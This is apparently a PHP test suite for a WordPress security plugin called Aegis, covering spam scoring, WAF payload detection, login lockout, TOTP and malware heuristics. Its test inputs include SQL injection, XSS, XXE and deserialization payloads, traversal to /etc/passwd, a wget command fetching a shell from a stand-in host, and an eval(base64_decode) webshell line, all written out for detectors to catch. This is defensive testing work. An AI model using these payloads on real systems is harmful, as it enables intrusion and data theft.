<?php
// Aegis synthetic test suite. Runs against a temp state dir; touches no
// production data. Usage: AEGIS_STATE_DIR=/tmp/aegis-test php tests/run.php
declare(strict_types=1);
if (!getenv('AEGIS_STATE_DIR')) putenv('AEGIS_STATE_DIR=/tmp/aegis-test-' . getmypid());
require_once dirname(__DIR__) . '/core/aegis-lib.php';
aegis_ensure_state();

$pass = 0; $fail = 0;
function check(string $name, bool $cond, string $extra = ''): void {
    global $pass, $fail;
    if ($cond) { $pass++; echo "PASS {$name}\n"; }
    else { $fail++; echo "FAIL {$name} {$extra}\n"; }
}

// Spam patterns from Dec 29 must score reject/quarantine
foreach ([
    ['casino_777seo', 'x@gmail.com', '', ''],
    ['astrologiy_pro', 'x@gmail.com', '', ''],
    ['fizicheskaya_ohrana', 'x@gmail.com', '', ''],
    ['xKqzvLmPwR', 'a@a.com', '', ''],
    ['johnsmith', 'a@a.com', 'John', 'Smith'],
    ['tempuser', 'x@mailinator.com', 'Temp', 'User'],
    ['generatedname', 'x@gmail.com', 'Generatedname Generatedname', 'Generatedname'],
] as [$u, $e, $f, $l]) {
    $v = aegis_spam_score($u, $e, $f, $l);
    check("spam rejected/quarantined: {$u}/{$e}", $v['score'] >= 45, 'score=' . $v['score']);
}
// Legitimate Nigerian/Canadian names must pass clean
foreach ([
    ['adewale.ogunleye', 'adewale@gmail.com', 'Adewale', 'Ogunleye'],
    ['chiamaka.nwosu', 'chiamaka.nwosu@yahoo.com', 'Chiamaka', 'Nwosu'],
    ['jeanfrancois.tremblay', 'jf.tremblay@outlook.com', 'Jean-Francois', 'Tremblay'],
    ['maryjane.oconnor', 'mj.oconnor@gmail.com', 'Mary-Jane', "O'Connor"],
    ['izuchukwu.ogbuju', 'izuchrisa@gmail.com', 'Izuchukwu', 'Ogbuju'],
    ['ngozi.eze', 'ngozi.eze@gmail.com', 'Ngozi', 'Eze'],
    ['sarah.macdonald', 'sarah.macdonald@icloud.com', 'Sarah', 'MacDonald'],
    ['oluwaseun.adebayo', 'seun.adebayo@gmail.com', 'Oluwaseun', 'Adebayo'],
] as [$u, $e, $f, $l]) {
    $v = aegis_spam_score($u, $e, $f, $l);
    check("legit passes: {$f} {$l}", $v['score'] < 45, 'score=' . $v['score'] . ' ' . implode(';', $v['reasons']));
}

// Payload scan
check('sqli detected', aegis_payload_scan('1 UNION SELECT password FROM users')[0]['rule'] === 'sqli');
check('xss detected', aegis_payload_scan('"><script>alert(1)</script>')[0]['rule'] !== null);
check('traversal detected', count(aegis_payload_scan('../../etc/passwd')) >= 1);
check('clean text passes', aegis_payload_scan('Excel pivot tables for beginners') === []);
check('webhook allowlisted', aegis_path_allowlisted('/?wc-api=WC_Gateway_Paystack')
    && aegis_path_allowlisted('/wp-json/wc/store/v1/checkout')
    && aegis_path_allowlisted('/eden/chat.php'));
check('wc v3 rest not blanket allowlisted', !aegis_path_allowlisted('/wp-json/wc/v3/orders'));
check('oauth not blanket allowlisted', !aegis_path_allowlisted('/oauth/authorize'));
check('career action allowlisted', aegis_career_action('sv_resume_builder_generate'));

// Upload script check
check('php upload blocked', aegis_upload_script_check('shell.php') !== null);
check('double ext blocked', aegis_upload_script_check('shell.php.jpg') !== null);
check('jpg allowed', aegis_upload_script_check('photo.jpg') === null);
check('pdf allowed', aegis_upload_script_check('cv.pdf') === null);

// Cloudflare real IP: header trusted only from CF peer
check('cf header trusted from cf peer',
    aegis_real_ip(['REMOTE_ADDR' => '104.16.1.1', 'HTTP_CF_CONNECTING_IP' => '41.58.1.2']) === '41.58.1.2');
check('cf header spoof rejected',
    aegis_real_ip(['REMOTE_ADDR' => '41.58.9.9', 'HTTP_CF_CONNECTING_IP' => '1.2.3.4']) === '41.58.9.9');
check('refuse block cloudflare ip', aegis_block_ip('104.16.1.1', 60, 'test')['ok'] === false);

// Rate limit
$allowed = 0;
for ($i = 0; $i < 7; $i++) { [$ok] = aegis_rate_hit('test', '1.2.3.4', 5, 60); if ($ok) $allowed++; }
check('rate limit allows 5 then blocks', $allowed === 5, "allowed={$allowed}");

// Login lockout progressive + owner per-IP only + unblock
for ($i = 0; $i < 5; $i++) $r = aegis_login_failure('izuchrisa@gmail.com', '41.58.1.2', 'fp1', true);
check('admin account locks after 5 fails from one IP', !empty($r['locked']));
check('lock caps admin at 15 min', ($r['retry_after'] ?? 0) <= 900);
check('owner from another IP not locked',
    aegis_login_lock_check('izuchrisa@gmail.com', '99.99.99.99', 'fp2') === null);
check('locked ip is locked', aegis_login_lock_check('izuchrisa@gmail.com', '41.58.1.2', 'fp1') !== null);
aegis_unblock('izuchrisa@gmail.com');
check('one-tap unblock clears', aegis_login_lock_check('izuchrisa@gmail.com', '41.58.1.2', 'fp1') === null);
// Credential stuffing across accounts from one IP
for ($i = 0; $i < 25; $i++) $r = aegis_login_failure('user' . $i, '41.58.7.7', 'fpX', false);
check('ip aggregate stuffing locks', aegis_login_lock_check('anyone', '41.58.7.7', 'other') !== null);

// Approvals: typed, idempotent, atomic claim, expiry
check('untyped action refused', aegis_approval_create('rm_rf_everything', [], 'x') === null);
$a1 = aegis_approval_create('block_ip_temp', ['ip' => '41.58.3.3', 'minutes' => 60], 'test');
$a2 = aegis_approval_create('block_ip_temp', ['ip' => '41.58.3.3', 'minutes' => 60], 'test again');
check('approval idempotent', $a1['id'] === $a2['id']);
check('claim once', aegis_approval_claim($a1['id'], 'chris') !== null);
check('second claim refused', aegis_approval_claim($a1['id'], 'chris') === null);
aegis_approval_finish($a1['id'], 'done', ['result' => 'test']);

// Audit hash chain
aegis_audit('test.event', ['n' => 1]);
$v = aegis_audit_verify();
check('audit chain intact', $v['ok'] && $v['entries'] >= 3, json_encode($v));

// Incident dedupe
$i1 = aegis_incident('high', 'test', 'Test incident', 'detail', 'test-fp', []);
$i2 = aegis_incident('high', 'test', 'Test incident', 'detail', 'test-fp', []);
check('incident deduped with count', $i1['id'] === $i2['id'] && $i2['count'] === 2);

// Plain text + severity
check('plain strips asterisks', !str_contains(aegis_plain('**bold** and *star*'), '*'));
check('security changelog high', aegis_changelog_severity('Fixed XSS vulnerability')['severity'] === 'high');
check('empty changelog unverified', aegis_changelog_severity('')['verified'] === false);

// Kill switch config round-trip
$cfg = aegis_config(); $cfg['mode'] = 'paused'; aegis_config_save($cfg);
check('kill switch paused persists', aegis_config()['mode'] === 'paused');
$cfg['mode'] = 'active'; aegis_config_save($cfg);
check('kill switch active persists', aegis_config()['mode'] === 'active');

// Expanded WAF signatures (2026-12-29)
$wafCases = [
    ['sqli comment splice', '1 un/**/ion sel/**/ect password', 'sqli'],
    ['sqli double encoded', '1%2520UNION%2520SELECT%2520password', 'sqli'],
    ['sqli tautology', "x' OR 1=1--", 'sqli'],
    ['sqli stacked', '1; DROP TABLE users', 'sqli'],
    ['xss svg handler', '<svg onload=alert(1)>', 'xss'],
    ['xss img handler', '<img src=x onerror=alert(1)>', 'xss'],
    ['xss javascript uri', 'javascript:alert(document.cookie)', 'xss'],
    ['traversal encoded', '%2e%2e%2f%2e%2e%2fetc%2fpasswd', 'traversal'],
    ['rce pipe', 'x;wget http://evil.example/shell', 'rce'],
    ['rce dynamic call', '$_GET[cmd]()', 'rce'],
    ['xxe entity', '<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>', 'xxe'],
    ['deserialization object', 'O:8:"stdClass":1:{s:3:"cmd";s:2:"id";}', 'deserialization'],
    ['xmlrpc multicall', '<methodName>system.multicall</methodName>', 'wp_exploit'],
    ['role escalation probe', 'user_role=administrator', 'wp_exploit'],
];
foreach ($wafCases as [$name, $payload, $rule]) {
    $hits = array_column(aegis_payload_scan($payload), 'rule');
    check("waf {$name}", in_array($rule, $hits, true), implode(',', $hits));
}
check('deserialization json-escaped detected',
    in_array('deserialization', array_column(aegis_payload_scan(
        json_encode(['q' => addslashes('O:8:"stdClass":1:{s:3:"cmd";s:2:"id";}')])), 'rule'), true));
check('clean sql lesson text passes', aegis_payload_scan('How to join two tables in Excel Power Query') === []);
check('clean resume text passes', aegis_payload_scan('Data analyst, Excel, Power BI, SQL reporting for sales teams') === []);

// Virtual patching on request shape
check('vp env probe', aegis_virtual_patch_check('/.env', 'GET', '', false) !== null);
check('vp git probe', aegis_virtual_patch_check('/.git/config', 'GET', '', false) !== null);
check('vp backup download', aegis_virtual_patch_check('/wp-content/updraft/backup.zip', 'GET', '', false) !== null);
check('vp sv-backups download', aegis_virtual_patch_check('/wp-content/uploads/sv-backups/db.sql', 'GET', '', false) !== null);
check('vp php in uploads', aegis_virtual_patch_check('/wp-content/uploads/2026/shell.php', 'GET', '', false) !== null);
check('vp author enumeration', aegis_virtual_patch_check('/', 'GET', 'author=1', false) !== null);
check('vp rest user enumeration', aegis_virtual_patch_check('/wp-json/wp/v2/users', 'GET', '', false) !== null);
check('vp rest me allowed', aegis_virtual_patch_check('/wp-json/wp/v2/users/me', 'GET', '', false) === null);
check('vp unauth rest write', aegis_virtual_patch_check('/wp-json/wp/v2/settings', 'POST', '', false) !== null);
check('vp file editor', aegis_virtual_patch_check('/wp-admin/plugin-editor.php', 'GET', '', true) !== null);
check('vp homepage clean', aegis_virtual_patch_check('/', 'GET', '', false) === null);
check('vp courses clean', aegis_virtual_patch_check('/courses/', 'GET', '', false) === null);
check('vp course image clean', aegis_virtual_patch_check('/wp-content/uploads/2026/excel.jpg', 'GET', '', false) === null);

// Critical email alerts: relevance, spam check, dry-run queue
check('alert spam check clean', aegis_alert_spam_check('[Aegis CRITICAL] Test',
    "Detail here.\nReview: https://skillzversity.com/security/\n")['ok']);
check('alert spam check triggers', !aegis_alert_spam_check('FREE MONEY winner',
    'act now http://a.example http://b.example http://c.example')['ok']);
$cfg = aegis_config(); $cfg['alerts']['email_to'] = 'owner@example.com'; $cfg['alerts']['dry_run'] = true;
aegis_config_save($cfg);
$alertRow = aegis_alert_critical(['id' => 'inc-test1', 'kind' => 'test_kind', 'title' => 'Test critical',
    'detail' => 'detail', 'fingerprint' => 'test-fp-1', 'first_seen' => aegis_iso(), 'count' => 1]);
check('critical alert dry-run queued', $alertRow['status'] === 'dry_run', $alertRow['status']);
aegis_alert_queue_record(['ts' => aegis_iso(), 'incident_id' => 'inc-seed', 'kind' => 'seed_kind',
    'fingerprint' => 'test-fp-1', 'to' => 'owner@example.com', 'subject' => 'seed',
    'spam' => ['score' => 0, 'reasons' => [], 'ok' => true], 'status' => 'sent']);
$alertRow2 = aegis_alert_critical(['id' => 'inc-test1', 'kind' => 'test_kind', 'title' => 'Test critical',
    'detail' => 'detail', 'fingerprint' => 'test-fp-1', 'first_seen' => aegis_iso(), 'count' => 1],
    null, true);
check('critical alert duplicate suppressed', $alertRow2['status'] === 'suppressed_duplicate', $alertRow2['status']);

// TOTP: RFC 6238 vectors + enrollment + replay + recovery
check('totp rfc vector', aegis_totp_code('GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ', 59) === '287082',
    (string) aegis_totp_code('GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ', 59));
$enroll = aegis_totp_enroll_start(4242, 'testadmin');
check('totp enroll secret issued', strlen($enroll['secret']) >= 26 && str_starts_with($enroll['otpauth_uri'], 'otpauth://totp/'));
$badConfirm = aegis_totp_enroll_confirm(4242, '000000');
check('totp bad confirm rejected', empty($badConfirm['ok']));
$goodCode = aegis_totp_code($enroll['secret']);
$confirm = aegis_totp_enroll_confirm(4242, $goodCode);
check('totp enroll confirmed with recovery codes', !empty($confirm['ok']) && count($confirm['recovery_codes']) === 10);
check('totp status enrolled', aegis_totp_status(4242)['enrolled']);
$storeRaw = (string) file_get_contents(aegis_state_dir() . '/twofactor.json');
check('totp secret not stored plain', !str_contains($storeRaw, $enroll['secret']));
check('recovery codes not stored plain', !str_contains($storeRaw, str_replace('-', '', $confirm['recovery_codes'][0])));
$login1 = aegis_totp_login_verify(4242, aegis_totp_code($enroll['secret']));
check('totp login code accepted', !empty($login1['ok']) && $login1['method'] === 'totp');
$login2 = aegis_totp_login_verify(4242, aegis_totp_code($enroll['secret']));
check('totp replay rejected', empty($login2['ok']) && ($login2['error'] ?? '') === 'code_replayed');
$rec = aegis_totp_login_verify(4242, $confirm['recovery_codes'][0]);
check('recovery code accepted once', !empty($rec['ok']) && $rec['method'] === 'recovery' && $rec['recovery_left'] === 9);
$rec2 = aegis_totp_login_verify(4242, $confirm['recovery_codes'][0]);
check('recovery code reuse rejected', empty($rec2['ok']));
check('totp disable needs valid code', empty(aegis_totp_disable(4242, '111111')['ok']));
aegis_totp_reset_user(4242, 'owner');
check('totp reset clears enrollment', !aegis_totp_status(4242)['enrolled']);

// Malware heuristics
check('malware eval base64 critical',
    aegis_malware_scan_content('<?php eval(base64_decode($_POST["x"]));')[0]['severity'] === 'critical');
check('malware dynamic superglobal critical',
    count(array_filter(aegis_malware_scan_content('<?php $_GET["c"]();'),
        fn($f) => $f['severity'] === 'critical')) >= 1);
check('comment prose is not malware',
    aegis_malware_scan_content('<?php // For dynamic population we require $_GET. $x = 1;') === []);
check('clean php passes heuristics',
    aegis_malware_scan_content('<?php add_action("init", function () { echo esc_html("hi"); });') === []);


echo "\n{$pass} passed, {$fail} failed\n";
exit($fail ? 1 : 0);
